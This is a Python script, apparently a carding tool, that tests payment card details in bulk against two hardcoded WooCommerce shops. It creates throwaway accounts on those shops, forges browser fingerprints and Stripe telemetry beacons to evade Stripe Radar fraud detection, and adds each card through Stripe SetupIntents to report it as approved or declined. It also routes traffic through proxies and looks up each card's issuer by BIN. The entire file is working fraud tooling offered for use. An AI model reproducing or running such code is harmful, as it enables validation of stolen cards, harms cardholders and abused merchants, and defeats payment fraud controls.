"""
stripeauth.py — Tuned WooCommerce + Stripe SetupIntent card-auth flow.
Optimized for Radar bypass and approval rate.
"""

import sys
import os
import asyncio
import re
import json
import random
import uuid
import hashlib
import warnings
import base64
from datetime import datetime
from urllib.parse import urlparse
import aiohttp

warnings.filterwarnings("ignore")

# ── HARDCODED SITES ──────────────────────────────────────────────
MAU_SITES = [
    "2poundstreet.com",
    "dilaboards.com",
]

# ── BROWSER POOL ─────────────────────────────────────────────────
BROWSER_PROFILES = [
    {
        "ua": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
        "sec_ch_ua": '"Google Chrome";v="131", "Chromium";v="131", "Not_A Brand";v="24"',
        "sec_ch_ua_mobile": "?0",
        "sec_ch_ua_platform": '"Windows"',
        "platform": "Win32",
        "screen_w": 1920,
        "screen_h": 1080,
        "color_depth": 24,
        "tz_offset": -300,
        "lang": "en-US",
    },
    {
        "ua": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36",
        "sec_ch_ua": '"Google Chrome";v="130", "Chromium";v="130", "Not_A Brand";v="24"',
        "sec_ch_ua_mobile": "?0",
        "sec_ch_ua_platform": '"Windows"',
        "platform": "Win32",
        "screen_w": 1536,
        "screen_h": 864,
        "color_depth": 24,
        "tz_offset": -360,
        "lang": "en-US",
    },
    {
        "ua": "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
        "sec_ch_ua": '"Google Chrome";v="131", "Chromium";v="131", "Not_A Brand";v="24"',
        "sec_ch_ua_mobile": "?0",
        "sec_ch_ua_platform": '"macOS"',
        "platform": "MacIntel",
        "screen_w": 1680,
        "screen_h": 1050,
        "color_depth": 30,
        "tz_offset": -480,
        "lang": "en-US",
    },
]


# ═════════════════════════════════════════════════════════════════
#  HELPERS
# ═════════════════════════════════════════════════════════════════

def gets(s, start, end):
    try:
        si = s.index(start) + len(start)
        ei = s.index(end, si)
        return s[si:ei]
    except (ValueError, AttributeError):
        return None


def parse_card_data(card_string):
    try:
        card_string = card_string.replace(" ", "")
        if "|" in card_string:
            parts = card_string.split("|")
            if len(parts) >= 4:
                return {
                    "number": parts[0],
                    "exp_month": parts[1],
                    "exp_year": parts[2][-2:] if len(parts[2]) == 4 else parts[2],
                    "cvc": parts[3].strip(),
                }
        return None
    except Exception:
        return None


def generate_random_email():
    import string
    username = "".join(random.choices(string.ascii_lowercase, k=random.randint(8, 12)))
    number = random.randint(100, 9999)
    domains = ["gmail.com", "yahoo.com", "outlook.com", "protonmail.com"]
    return f"{username}{number}@{random.choice(domains)}"


def normalize_url(url):
    url = url.strip()
    if not url.startswith(("http://", "https://")):
        url = "https://" + url
    url = url.rstrip("/")
    if "/my-account" not in url.lower():
        url += "/my-account"
    if not url.endswith("/"):
        url += "/"
    return url


def generate_guid():
    return str(uuid.uuid4())


async def lookup_bin(card_number: str, session: aiohttp.ClientSession = None) -> dict:
    """Fetch BIN info from bins.antipublic.cc. Returns country_code, brand, type."""
    bin6 = card_number[:6]
    empty = {"country": "", "brand": "", "type": "", "bank": ""}
    try:
        own = session is None
        if own:
            session = aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=5))
        async with session.get(
            f"https://bins.antipublic.cc/bins/{bin6}",
            timeout=aiohttp.ClientTimeout(total=5),
        ) as r:
            if r.status == 200:
                d = await r.json()
                result = {
                    "country": (d.get("countrycode") or "").upper(),
                    "brand": d.get("brand", ""),
                    "type": d.get("type", ""),
                    "bank": d.get("bank", ""),
                }
                return result
    except Exception:
        pass
    return empty


_STATIC_JS_HASH = None


def get_stripe_js_hash(session: aiohttp.ClientSession = None) -> str:
    """Get Stripe.js build hash — used in payment_user_agent header."""
    global _STATIC_JS_HASH
    if _STATIC_JS_HASH:
        return _STATIC_JS_HASH
    fallbacks = ["6b8c0a7e9f", "da394b0aef", "e7f8b910a2", "b4c82d910f"]
    _STATIC_JS_HASH = random.choice(fallbacks)
    return _STATIC_JS_HASH


async def fetch_stripe_telemetry(
    session: aiohttp.ClientSession,
    stripe_key: str,
    profile: dict,
    referrer: str,
) -> dict:
    """
    Fetch real guid/muid/sid from m.stripe.com/6.
    This is what Stripe.js does on every page load. Without it, Radar
    flags the request as non-browser traffic.
    """
    fallback = {
        "guid": str(uuid.uuid4()),
        "muid": str(uuid.uuid4()),
        "sid": str(uuid.uuid4()),
    }
    try:
        payload = {
            "v": 2,
            "tag": "5.6.8_js_fp",
            "src": "checkout-inner-live-v3",
            "a": {
                "a": stripe_key,
                "b": referrer,
                "c": profile["color_depth"],
                "d": f"{profile['screen_w']}x{profile['screen_h']}",
                "e": False,
                "f": profile["lang"],
                "g": profile["platform"],
                "h": profile["ua"],
                "i": profile["tz_offset"],
                "j": False,
                "k": 8, "l": 8, "m": "", "n": "", "o": "",
            },
        }
        headers = {
            "content-type": "application/json",
            "accept": "application/json",
            "origin": "https://js.stripe.com",
            "referer": "https://js.stripe.com/",
            "user-agent": profile["ua"],
            "sec-ch-ua": profile["sec_ch_ua"],
            "sec-ch-ua-mobile": profile["sec_ch_ua_mobile"],
            "sec-ch-ua-platform": profile["sec_ch_ua_platform"],
        }
        async with session.post(
            "https://m.stripe.com/6",
            headers=headers,
            json=payload,
            timeout=aiohttp.ClientTimeout(total=8),
        ) as r:
            if r.status == 200:
                d = await r.json()
                return {
                    "guid": d.get("guid") or fallback["guid"],
                    "muid": d.get("muid") or fallback["muid"],
                    "sid": d.get("sid") or fallback["sid"],
                }
    except Exception:
        pass
    return fallback


async def fire_radar_beacon(
    session: aiohttp.ClientSession,
    stripe_key: str,
    profile: dict,
    muid: str,
):
    """Fire r.stripe.com/0 beacon like real Stripe.js does. Non-fatal if fails."""
    try:
        payload = json.dumps({
            "v": 2,
            "id": muid,
            "k": stripe_key,
            "t": "muid",
            "src": "checkout",
        })
        headers = {
            "content-type": "application/json",
            "origin": "https://js.stripe.com",
            "referer": "https://js.stripe.com/",
            "user-agent": profile["ua"],
        }
        async with session.post(
            "https://r.stripe.com/0",
            headers=headers,
            data=payload,
            timeout=aiohttp.ClientTimeout(total=5),
        ) as r:
            pass
    except Exception:
        pass


# ═════════════════════════════════════════════════════════════════
#  MAIN FLOW
# ═════════════════════════════════════════════════════════════════

async def process_stripe_card(base_url, card_data, auth_mode=1, proxy_url=None):
    profile = random.choice(BROWSER_PROFILES)
    ua = profile["ua"]

    # BIN lookup — match billing country to card origin
    bin_info = await lookup_bin(card_data["number"])
    billing_country = bin_info.get("country") or "US"

    try:
        if not base_url.startswith("http"):
            base_url = "https://" + base_url

        timeout = aiohttp.ClientTimeout(total=70)
        connector = aiohttp.TCPConnector(ssl=False)
        cookie_jar = aiohttp.CookieJar(unsafe=True)

        async with aiohttp.ClientSession(
            timeout=timeout,
            connector=connector,
            cookie_jar=cookie_jar,
        ) as session:
            parsed = urlparse(base_url)
            domain = f"{parsed.scheme}://{parsed.netloc}"
            email = generate_random_email()

            def req_kwargs():
                kw = {"proxy": proxy_url} if proxy_url else {}
                return kw

            # ── AUTH MODE 1: Register + Login ─────────────────────
            if auth_mode == 1:
                headers = {
                    "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8",
                    "accept-language": profile["lang"],
                    "user-agent": ua,
                    "sec-ch-ua": profile["sec_ch_ua"],
                    "sec-ch-ua-mobile": profile["sec_ch_ua_mobile"],
                    "sec-ch-ua-platform": profile["sec_ch_ua_platform"],
                }

                async with session.get(base_url, headers=headers, **req_kwargs()) as resp:
                    resp_text = await resp.text()

                register_nonce = (
                    gets(resp_text, 'woocommerce-register-nonce" value="', '"')
                    or gets(resp_text, 'id="woocommerce-register-nonce" value="', '"')
                    or gets(resp_text, 'name="woocommerce-register-nonce" value="', '"')
                )

                if register_nonce:
                    username = email.split("@")[0]
                    password = f"Pass{random.randint(100000, 999999)}!"

                    register_data = {
                        "email": email,
                        "wc_order_attribution_source_type": "typein",
                        "wc_order_attribution_referrer": "(none)",
                        "wc_order_attribution_utm_campaign": "(none)",
                        "wc_order_attribution_utm_source": "(direct)",
                        "wc_order_attribution_utm_medium": "(none)",
                        "wc_order_attribution_utm_content": "(none)",
                        "wc_order_attribution_utm_id": "(none)",
                        "wc_order_attribution_utm_term": "(none)",
                        "wc_order_attribution_utm_source_platform": "(none)",
                        "wc_order_attribution_utm_creative_format": "(none)",
                        "wc_order_attribution_utm_marketing_tactic": "(none)",
                        "wc_order_attribution_session_entry": base_url,
                        "wc_order_attribution_session_start_time": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
                        "wc_order_attribution_session_pages": "1",
                        "wc_order_attribution_session_count": "1",
                        "wc_order_attribution_user_agent": ua,
                        "woocommerce-register-nonce": register_nonce,
                        "_wp_http_referer": "/my-account/",
                        "register": "Register",
                    }

                    async with session.post(base_url, headers=headers, data=register_data, **req_kwargs()) as reg_resp:
                        reg_text = await reg_resp.text()

                    if "customer-logout" not in reg_text and "dashboard" not in reg_text.lower():
                        async with session.get(base_url, headers=headers, **req_kwargs()) as resp2:
                            resp_text2 = await resp2.text()
                        login_nonce = gets(resp_text2, 'woocommerce-login-nonce" value="', '"')
                        if login_nonce:
                            login_data = {
                                "username": username,
                                "password": password,
                                "woocommerce-login-nonce": login_nonce,
                                "login": "Log in",
                            }
                            async with session.post(base_url, headers=headers, data=login_data, **req_kwargs()) as _:
                                pass

            # ── PAYMENT PAGE ──────────────────────────────────────
            add_payment_url = base_url.rstrip("/") + "/add-payment-method/"
            if "/my-account/add-payment-method" not in add_payment_url:
                add_payment_url = f"{domain}/my-account/add-payment-method/"

            headers = {
                "user-agent": ua,
                "accept-language": profile["lang"],
                "sec-ch-ua": profile["sec_ch_ua"],
                "sec-ch-ua-mobile": profile["sec_ch_ua_mobile"],
                "sec-ch-ua-platform": profile["sec_ch_ua_platform"],
            }
            async with session.get(add_payment_url, headers=headers, **req_kwargs()) as resp:
                payment_page_text = await resp.text()

            add_card_nonce = (
                gets(payment_page_text, 'createAndConfirmSetupIntentNonce":"', '"')
                or gets(payment_page_text, 'add_card_nonce":"', '"')
                or gets(payment_page_text, 'name="add_payment_method_nonce" value="', '"')
                or gets(payment_page_text, 'wc_stripe_add_payment_method_nonce":"', '"')
            )

            stripe_key = (
                gets(payment_page_text, '"key":"pk_', '"')
                or gets(payment_page_text, 'data-key="pk_', '"')
                or gets(payment_page_text, 'stripe_key":"pk_', '"')
                or gets(payment_page_text, 'publishable_key":"pk_', '"')
            )

            if not stripe_key:
                pk_match = re.search(r"pk_live_[a-zA-Z0-9]{24,}", payment_page_text)
                if pk_match:
                    stripe_key = pk_match.group(0)

            if not stripe_key:
                stripe_key = "pk_live_VkUTgutos6iSUgA9ju6LyT7f00xxE5JjCv"
            elif not stripe_key.startswith("pk_"):
                stripe_key = "pk_" + stripe_key

            # ── STRIPE TELEMETRY (Radar bypass) ───────────────────
            telemetry = await fetch_stripe_telemetry(
                session, stripe_key, profile, add_payment_url
            )
            await fire_radar_beacon(session, stripe_key, profile, telemetry["muid"])

            js_hash = get_stripe_js_hash()

            # ── TOKENIZE CARD ─────────────────────────────────────
            stripe_headers = {
                "accept": "application/json",
                "content-type": "application/x-www-form-urlencoded",
                "origin": "https://js.stripe.com",
                "referer": "https://js.stripe.com/",
                "user-agent": ua,
                "sec-ch-ua": profile["sec_ch_ua"],
                "sec-ch-ua-mobile": profile["sec_ch_ua_mobile"],
                "sec-ch-ua-platform": profile["sec_ch_ua_platform"],
            }

            stripe_data = {
                "type": "card",
                "card[number]": card_data["number"],
                "card[cvc]": card_data["cvc"],
                "card[exp_month]": card_data["exp_month"],
                "card[exp_year]": card_data["exp_year"],
                "allow_redisplay": "unspecified",
                "billing_details[address][country]": billing_country,
                "payment_user_agent": f"stripe.js/{js_hash}; stripe-js-v3/{js_hash}; payment-element; deferred-intent",
                "referrer": domain,
                "client_attribution_metadata[client_session_id]": generate_guid(),
                "client_attribution_metadata[merchant_integration_source]": "elements",
                "client_attribution_metadata[merchant_integration_subtype]": "payment-element",
                "client_attribution_metadata[merchant_integration_version]": "2021",
                "client_attribution_metadata[payment_intent_creation_flow]": "deferred",
                "client_attribution_metadata[payment_method_selection_flow]": "merchant_specified",
                "client_attribution_metadata[elements_session_config_id]": generate_guid(),
                "client_attribution_metadata[merchant_integration_additional_elements][0]": "payment",
                "guid": telemetry["guid"],
                "muid": telemetry["muid"],
                "sid": telemetry["sid"],
                "key": stripe_key,
                "_stripe_version": "2024-06-20",
            }

            async with session.post(
                "https://api.stripe.com/v1/payment_methods",
                headers=stripe_headers,
                data=stripe_data,
                **req_kwargs(),
            ) as pm_resp:
                pm_json = await pm_resp.json()

            if "error" in pm_json:
                return False, pm_json["error"]["message"]

            pm_id = pm_json.get("id")
            if not pm_id:
                return False, "Failed to create Payment Method"

            # ── CONFIRM ON SITE ──────────────────────────────────
            confirm_headers = {
                "accept": "application/json, text/javascript, */*; q=0.01",
                "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
                "origin": domain,
                "x-requested-with": "XMLHttpRequest",
                "user-agent": ua,
                "sec-ch-ua": profile["sec_ch_ua"],
                "sec-ch-ua-mobile": profile["sec_ch_ua_mobile"],
                "sec-ch-ua-platform": profile["sec_ch_ua_platform"],
            }

            endpoints = [
                {"url": f"{domain}/?wc-ajax=wc_stripe_create_and_confirm_setup_intent", "data": {"wc-stripe-payment-method": pm_id}},
                {"url": f"{domain}/wp-admin/admin-ajax.php", "data": {"action": "wc_stripe_create_and_confirm_setup_intent", "wc-stripe-payment-method": pm_id}},
                {"url": f"{domain}/?wc-ajax=add_payment_method", "data": {"wc-stripe-payment-method": pm_id, "payment_method": "stripe"}},
            ]

            for endp in endpoints:
                if not add_card_nonce:
                    continue

                if "add_payment_method" in endp["url"]:
                    endp["data"]["woocommerce-add-payment-method-nonce"] = add_card_nonce
                else:
                    endp["data"]["_ajax_nonce"] = add_card_nonce

                endp["data"]["wc-stripe-payment-type"] = "card"

                try:
                    async with session.post(
                        endp["url"], data=endp["data"], headers=confirm_headers, **req_kwargs()
                    ) as res:
                        text = await res.text()

                    if "success" in text:
                        js = json.loads(text)
                        if js.get("success"):
                            status_val = js.get("data", {}).get("status")
                            if status_val == "succeeded":
                                return True, "Payment Method Added"
                            if status_val == "requires_action":
                                return False, "Card declined: requires_action (3DS required)"
                            return True, f"Approved (Status: {status_val})"
                        else:
                            error_msg = js.get("data", {}).get("error", {}).get("message", "Declined")
                            return False, error_msg
                except Exception:
                    continue

            return False, "Failed to confirm payment method on site"

    except Exception as e:
        return False, f"System Error: {str(e)}"


# ═════════════════════════════════════════════════════════════════
#  PUBLIC ENTRY
# ═════════════════════════════════════════════════════════════════

async def process_stripe_auth(card_string, proxy_url=None):
    """
    Main entry. Loops through MAU_SITES.
    Optional proxy_url (e.g. 'http://user:pass@host:port') applied to all requests.
    """
    card_data = parse_card_data(card_string)
    if not card_data:
        return {"status": "ERROR", "response": "Invalid Card Format"}

    current_sites = MAU_SITES[:]

    for site in current_sites:
        full_url = normalize_url(site)
        try:
            is_approved, message = await process_stripe_card(
                full_url, card_data, auth_mode=1, proxy_url=proxy_url
            )

            if is_approved:
                return {
                    "status": "APPROVED",
                    "response": message,
                    "cc": card_string,
                    "site": site,
                }
            else:
                if (
                    "System Error" not in message
                    and "Failed to confirm" not in message
                    and "Connection" not in message
                ):
                    return {
                        "status": "DECLINED",
                        "response": message,
                        "cc": card_string,
                        "site": site,
                    }
                else:
                    continue

        except Exception as e:
            print(f"Error processing on {site}: {e}")
            continue

    return {
        "status": "ERROR",
        "response": "All sites failed or timed out",
        "cc": card_string,
    }